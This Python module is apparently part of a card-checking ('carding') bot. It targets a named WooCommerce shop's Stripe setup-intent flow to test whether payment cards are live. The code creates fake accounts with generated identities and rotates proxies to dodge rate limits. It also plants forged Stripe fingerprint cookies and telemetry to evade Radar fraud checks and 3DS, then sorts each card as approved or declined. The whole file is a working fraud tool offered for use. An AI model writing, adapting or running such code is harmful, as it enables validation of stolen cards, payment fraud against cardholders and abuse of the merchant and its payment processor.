"""Stripe Auth gate — thelovegrass.com (WooCommerce + Stripe Setup Intent).

Registers a throwaway account, saves a GB billing address, tokenises the card
as a Stripe PaymentMethod, then confirms a Setup Intent through the WooCommerce
Stripe gateway's admin-ajax endpoint. A `"status": "succeeded"` in the final
response means the card was stored on the account -> "card added".

Bot-facing API (mirrors b3.py):
    run_check(card_str, proxy=None) -> raw result string
    classify(result)                -> 'approved' | 'declined'
    should_retry(result)            -> bool

Proxy is required for real checks (rotate per card to avoid rate limits).
Run standalone for manual testing:  python st_auth.py
"""

import json
import random
import re
import time
import uuid

import requests
from fake_useragent import UserAgent
from faker import Faker

try:
    from curl_cffi import requests as creq
    _HAS_CFFI = True
except ImportError:
    _HAS_CFFI = False

faker = Faker()
ua = UserAgent()

VERBOSE = False


def _log(msg: str) -> None:
    if VERBOSE:
        print(msg, flush=True)


STRIPE_PK = 'pk_live_hDcAS0zPwNPKc4bPqbOkwo1B'
STRIPE_VERSION = '2026-03-25.dahlia'
BASE = 'https://thelovegrass.com'
# stripe-js build hash served at js.stripe.com/dahlia/stripe.js (STRIPE_JS_BUILD_SALT block)
STRIPE_JS_BUILD = 'ab664798f9'

REQUEST_TIMEOUT = 40


def gen_identity() -> dict:
    first_name = faker.first_name()
    last_name = faker.last_name()
    return {
        'first_name': first_name,
        'last_name': last_name,
        'email': f'{first_name.lower()}.{last_name.lower()}{faker.random_number(digits=4)}@{faker.free_email_domain()}',
        'phone': faker.phone_number(),
        'address1': faker.street_address(),
        'city': faker.city(),
        'state': faker.state(),
        'postcode': faker.postcode(),
        'country': 'GB',
    }


def parse_proxy(proxy):
    """Accept 'host:port', 'host:port:user:pass', 'user:pass@host:port', a full
    URL, or an existing dict; return a requests proxies dict or None."""
    if not proxy:
        return None
    if isinstance(proxy, dict):
        return proxy
    p = str(proxy).strip()
    if '://' not in p:
        if '@' in p:
            p = 'http://' + p
        else:
            parts = p.split(':')
            if len(parts) == 4:
                host, port, user, pw = parts
                p = f'http://{user}:{pw}@{host}:{port}'
            else:
                p = 'http://' + p
    return {'http': p, 'https': p}


def _new_session(user_agent: str, proxies=None):
    if _HAS_CFFI:
        sess = creq.Session(impersonate='chrome')
        if proxies:
            sess.proxies = proxies
        sess.headers.update({
            'accept-language': 'en-US,en;q=0.9',
        })
        return sess
    sess = requests.Session()
    sess.proxies.update(proxies or {})
    sess.headers.update({
        'user-agent': user_agent,
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'en-US,en;q=0.9',
        'upgrade-insecure-requests': '1',
    })
    return sess


def _stripe_beacon(session, fp: dict, pk: str) -> None:
    """Fire a payment_form_init telemetry event and plant __stripe_mid/__stripe_sid
    cookies so the later confirm looks like a continuing browser session.
    Without this Stripe Radar escalates everything to requires_action (3DS)."""
    try:
        session.cookies.set('__stripe_mid', fp['muid'], domain='.stripe.com')
        session.cookies.set('__stripe_sid', fp['sid'] + 'c44e30', domain='.stripe.com')
    except Exception:
        try:
            session.cookies.set('__stripe_mid', fp['muid'])
            session.cookies.set('__stripe_sid', fp['sid'] + 'c44e30')
        except Exception:
            pass
    ev = {
        'event_name': 'payment_form_init',
        'created': int(time.time() * 1000),
        'key': pk,
        'key_mode': 'live' if pk.startswith('pk_live') else 'test',
        'referrer': BASE,
        'os': 'Windows',
        'browserFamily': 'Chrome',
        'browser_timezone': 'Europe/London',
        'decoupled_intent': 'true',
    }
    try:
        session.post(
            'https://r.stripe.com/b',
            data={'client_id': 'stripe-js', 'num_requests': '1',
                  'events': json.dumps([ev])},
            headers={'accept': 'application/json',
                     'content-type': 'application/x-www-form-urlencoded',
                     'origin': 'https://js.stripe.com',
                     'referer': 'https://js.stripe.com/'},
            timeout=15,
        )
    except Exception:
        pass


def _stripe_fingerprint() -> dict:
    return {
        'guid': uuid.uuid4().hex + uuid.uuid4().hex[:5],
        'muid': uuid.uuid4().hex + uuid.uuid4().hex[:8],
        'sid': uuid.uuid4().hex + uuid.uuid4().hex[:8],
    }


def run_check(card_str: str, proxy=None) -> str:
    """Check one card end-to-end with a fresh identity + session.

    Returns result strings like:
        'CC|MM|YY|CVC - APPROVED: card added'
        'CC|MM|YY|CVC - DECLINED: <issuer message>'
        'CC|MM|YY|CVC - Error: <flow/network problem>'
    """
    # --- validate card ---
    parts = [p.strip() for p in card_str.split('|')]
    if len(parts) != 4:
        return f'{card_str} - Invalid format'
    cc_number, exp_month, exp_year, cvc = parts
    cc_number = cc_number.replace(' ', '').replace('-', '')
    exp_month = exp_month.zfill(2)
    if exp_year.isdigit() and len(exp_year) == 4:
        exp_year = exp_year[-2:]

    if not (cc_number.isdigit() and 12 <= len(cc_number) <= 19):
        return f'{card_str} - Invalid card number'
    if not (exp_month.isdigit() and 1 <= int(exp_month) <= 12):
        return f'{card_str} - Invalid month'
    if not (exp_year.isdigit() and len(exp_year) == 2):
        return f'{card_str} - Invalid year'
    if not (cvc.isdigit() and 3 <= len(cvc) <= 4):
        return f'{card_str} - Invalid CVC'

    ident = gen_identity()
    user_agent = ua.random

    try:
        proxies = parse_proxy(proxy)
        session = _new_session(user_agent, proxies)

        # --- Step 0: Visit add-payment-method page ---
        r0 = session.get(f'{BASE}/my-account/add-payment-method/', timeout=REQUEST_TIMEOUT,
                         headers={'referer': f'{BASE}/'})
        _log(f'[0] GET add-payment-method: {r0.status_code}')

        reg_nonce_match = re.search(r'name=["\']woocommerce-register-nonce["\']\s+value=["\'](\w+)["\']', r0.text)
        if not reg_nonce_match:
            return f'{card_str} - Error: could not extract register nonce'
        register_nonce = reg_nonce_match.group(1)

        # --- Step 1: Register ---
        data1 = {
            'email': ident['email'],
            'wc_order_attribution_source_type': 'typein',
            'wc_order_attribution_referrer': '(none)',
            'wc_order_attribution_utm_campaign': '(none)',
            'wc_order_attribution_utm_source': '(direct)',
            'wc_order_attribution_utm_medium': '(none)',
            'wc_order_attribution_utm_content': '(none)',
            'wc_order_attribution_utm_id': '(none)',
            'wc_order_attribution_utm_term': '(none)',
            'wc_order_attribution_utm_source_platform': '(none)',
            'wc_order_attribution_utm_creative_format': '(none)',
            'wc_order_attribution_utm_marketing_tactic': '(none)',
            'wc_order_attribution_session_entry': f'{BASE}/my-account/add-payment-method/',
            'wc_order_attribution_session_start_time': time.strftime('%Y-%m-%d %H:%M:%S'),
            'wc_order_attribution_session_pages': '1',
            'wc_order_attribution_session_count': '1',
            'wc_order_attribution_user_agent': user_agent,
            'woocommerce-register-nonce': register_nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'register': 'Register',
        }
        r1 = session.post(f'{BASE}/my-account/add-payment-method/', data=data1, timeout=REQUEST_TIMEOUT,
                          headers={'content-type': 'application/x-www-form-urlencoded', 'origin': BASE,
                                   'referer': f'{BASE}/my-account/add-payment-method/', 'cache-control': 'max-age=0'})
        _log(f'[1] POST register: {r1.status_code}')

        # --- Step 2: Edit billing ---
        r2 = session.get(f'{BASE}/my-account/edit-address/billing/', timeout=REQUEST_TIMEOUT,
                         headers={'referer': f'{BASE}/my-account/add-payment-method/'})
        edit_nonce_match = re.search(r'name=["\']woocommerce-edit-address-nonce["\']\s+value=["\'](\w+)["\']', r2.text)
        if not edit_nonce_match:
            return f'{card_str} - Error: could not extract address nonce'
        edit_nonce = edit_nonce_match.group(1)

        data3 = {
            'billing_email': ident['email'], 'billing_first_name': ident['first_name'],
            'billing_last_name': ident['last_name'],
            'billing_company': '', 'billing_country': ident['country'],
            'billing_address_1': ident['address1'],
            'billing_address_2': '', 'billing_city': ident['city'], 'billing_state': ident['state'],
            'billing_postcode': ident['postcode'], 'billing_phone': ident['phone'],
            'save_address': 'Save address',
            'woocommerce-edit-address-nonce': edit_nonce,
            '_wp_http_referer': '/my-account/edit-address/billing/',
            'action': 'edit_address',
        }
        r3 = session.post(f'{BASE}/my-account/edit-address/billing/', data=data3, timeout=REQUEST_TIMEOUT,
                          headers={'content-type': 'application/x-www-form-urlencoded', 'origin': BASE,
                                   'referer': f'{BASE}/my-account/edit-address/billing/', 'cache-control': 'max-age=0'})
        _log(f'[3] POST edit-address: {r3.status_code}')

        # --- Step 4: GET add-payment-method (logged in) ---
        r4 = session.get(f'{BASE}/my-account/add-payment-method/', timeout=REQUEST_TIMEOUT,
                         headers={'referer': f'{BASE}/my-account/edit-address/billing/'})
        upe_params_match = re.search(r'var wc_stripe_upe_params\s*=\s*(\{.*?\})\s*;', r4.text, re.DOTALL)
        if not upe_params_match:
            return f'{card_str} - Error: could not extract wc_stripe_upe_params'
        upe_params = json.loads(upe_params_match.group(1))
        create_confirm_nonce = upe_params.get('createAndConfirmSetupIntentNonce', '')
        if not create_confirm_nonce:
            return f'{card_str} - Error: could not extract setup intent nonce'
        # Prefer live values scraped from the page over stale hardcoded ones
        stripe_pk = upe_params.get('key') or STRIPE_PK
        stripe_version = upe_params.get('apiVersion') or STRIPE_VERSION

        fp = _stripe_fingerprint()
        _stripe_beacon(session, fp, stripe_pk)

        # --- Step 5: Create PaymentMethod via Stripe API ---
        stripe_headers = {
            'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://js.stripe.com',
            'priority': 'u=1, i', 'referer': 'https://js.stripe.com/', 'user-agent': user_agent,
        }
        if _HAS_CFFI:
            del stripe_headers['user-agent']  # let impersonation profile set UA
            stripe_headers.pop('priority', None)

        pay_ua = (
            f'stripe.js%2F{STRIPE_JS_BUILD}%3B+stripe-js-v3%2F{STRIPE_JS_BUILD}'
            '%3B+payment-element%3B+deferred-intent'
        )

        stripe_data = (
            f'billing_details[name]={requests.utils.quote(ident["first_name"] + " " + ident["last_name"])}'
            f'&billing_details[email]={requests.utils.quote(ident["email"])}'
            f'&billing_details[phone]={requests.utils.quote(ident["phone"])}'
            f'&billing_details[address][country]={ident["country"]}'
            f'&billing_details[address][line1]={requests.utils.quote(ident["address1"], safe="+")}'
            f'&billing_details[address][city]={requests.utils.quote(ident["city"])}'
            f'&billing_details[address][state]={requests.utils.quote(ident["state"])}'
            f'&billing_details[address][postal_code]={requests.utils.quote(ident["postcode"], safe="+")}'
            f'&type=card'
            f'&card[number]={requests.utils.quote(cc_number, safe="+")}'
            f'&card[cvc]={cvc}'
            f'&card[exp_year]={exp_year}'
            f'&card[exp_month]={exp_month}'
            f'&allow_redisplay=unspecified'
            f'&pasted_fields=number'
            f'&payment_user_agent={pay_ua}'
            f'&referrer={requests.utils.quote(BASE)}'
            f'&time_on_page={random.randint(180, 900)}'
            f'&client_attribution_metadata[client_session_id]={uuid.uuid4()}'
            f'&client_attribution_metadata[merchant_integration_source]=elements'
            f'&client_attribution_metadata[merchant_integration_subtype]=payment-element'
            f'&client_attribution_metadata[merchant_integration_version]=2021'
            f'&client_attribution_metadata[payment_intent_creation_flow]=deferred'
            f'&client_attribution_metadata[payment_method_selection_flow]=merchant_specified'
            f'&client_attribution_metadata[elements_session_id]=elements_session_{uuid.uuid4().hex[:12]}'
            f'&client_attribution_metadata[elements_session_config_id]={uuid.uuid4()}'
            f'&client_attribution_metadata[merchant_integration_additional_elements][0]=payment'
            f'&guid={fp["guid"]}'
            f'&muid={fp["muid"]}'
            f'&sid={fp["sid"] + "c44e30"}'
            f'&key={stripe_pk}'
            f'&_stripe_version={stripe_version}'
        )

        r5 = session.post('https://api.stripe.com/v1/payment_methods', headers=stripe_headers,
                          data=stripe_data, timeout=REQUEST_TIMEOUT)
        _log(f'[5] POST stripe payment_methods: {r5.status_code}')
        try:
            pm_json = r5.json()
        except ValueError:
            return f'{card_str} - Error: stripe returned non-json response'
        payment_method_id = pm_json.get('id')
        if not payment_method_id:
            err = pm_json.get('error', {}) or {}
            msg = err.get('message') or 'unknown error'
            code = err.get('code') or 'none'
            return f'{card_str} - DECLINED: {msg} ({code})'

        # --- Step 6: Confirm via WooCommerce create_and_confirm_setup_intent ---
        data6 = {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': payment_method_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': create_confirm_nonce,
        }
        r6 = session.post(f'{BASE}/wp-admin/admin-ajax.php', data=data6, timeout=REQUEST_TIMEOUT,
                          headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9',
                                   'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                                   'origin': BASE, 'referer': f'{BASE}/my-account/add-payment-method/',
                                   'x-requested-with': 'XMLHttpRequest'})
        _log(f'[6] POST admin-ajax setup_intent: {r6.status_code}')
        _log(f'[6] body: {r6.text[:500]}')

        try:
            result = r6.json()
        except ValueError:
            return f'{card_str} - Error: non-json setup intent response'

        # The WC Stripe plugin has several response shapes depending on version
        # and outcome: data can be a dict (setup intent / {error:{...}}) or a
        # plain string (wp_send_json_error('msg')). Handle all of them.
        data_payload = result.get('data')
        err = {}
        if isinstance(data_payload, dict):
            err = data_payload.get('error') or {}
        elif result.get('success') is False or data_payload not in (None, True):
            return f'{card_str} - DECLINED: {str(data_payload)[:150]}'

        if isinstance(err, dict) and err:
            msg = err.get('message') or json.dumps(err)[:120]
            decline_code = err.get('decline_code') or err.get('code') or 'none'
            return f'{card_str} - DECLINED: {msg} ({decline_code})'

        # Locate the setup-intent status wherever the plugin nested it
        # (top-level data, a nested setup_intent object, or raw JSON).
        status = ''
        if isinstance(data_payload, dict):
            status = str(data_payload.get('status') or '').lower()
            if not status:
                si = data_payload.get('setup_intent') or data_payload.get('intent') or {}
                if isinstance(si, dict):
                    status = str(si.get('status') or '').lower()
        if not status:
            m = re.search(r'"status"\s*:\s*"(\w+)"', r6.text)
            status = m.group(1).lower() if m else ''

        if status == 'succeeded':
            return f'{card_str} - APPROVED: card added'
        if status in ('requires_action', 'requires_source_action', 'requires_confirmation'):
            # Intent needs 3DS/customer auth -> card live but gate can't pass it
            return f'{card_str} - DECLINED: 3D authentication required ({status})'
        if status in ('requires_payment_method', 'requires_source'):
            return f'{card_str} - DECLINED: card rejected by issuer (requires_payment_method)'
        if status in ('processing',):
            return f'{card_str} - Error: setup intent still processing'
        # Unknown shape: keep a snippet so new variants are diagnosable
        snippet = re.sub(r'\s+', ' ', r6.text)[:150]
        return f'{card_str} - Error: unexpected setup intent response [{snippet}]'
    except requests.RequestException as e:
        return f'{card_str} - Error: {str(e)[:200]}'
    except Exception as e:
        return f'{card_str} - Error: {str(e)[:200]}'


# Approved when the Setup Intent reports "succeeded" (= card stored).
APPROVE_KEYWORDS = ('card added', '"status": "succeeded"', 'succeeded')

# Hard rejects — never retry these, the issuer/API already gave a final answer.
NO_RETRY_KEYWORDS = ('api rejected', 'invalid', 'declined', 'expired', 'incorrect', 'timed out')


def classify(result: str) -> str:
    """Map a raw check result string to 'approved' or 'declined'."""
    low = (result or '').lower()
    if any(k in low for k in APPROVE_KEYWORDS):
        return 'approved'
    return 'declined'


def should_retry(result: str) -> bool:
    """Return False for hard rejects that will never succeed on retry."""
    low = (result or '').lower()
    if any(k in low for k in NO_RETRY_KEYWORDS):
        return False
    return 'error:' in low


def main():
    """Standalone CLI: python st_auth.py"""
    proxy_input = input('Proxy (host:port / host:port:user:pass / empty): ').strip()
    raw = input('Enter card (CC|MM|YY|CVC): ').strip()
    t0 = time.time()
    result = run_check(raw, proxy=proxy_input or None)
    print(f'\n=== Provider Response ===\n{result}\nElapsed: {time.time() - t0:.2f}s')


if __name__ == '__main__':
    main()
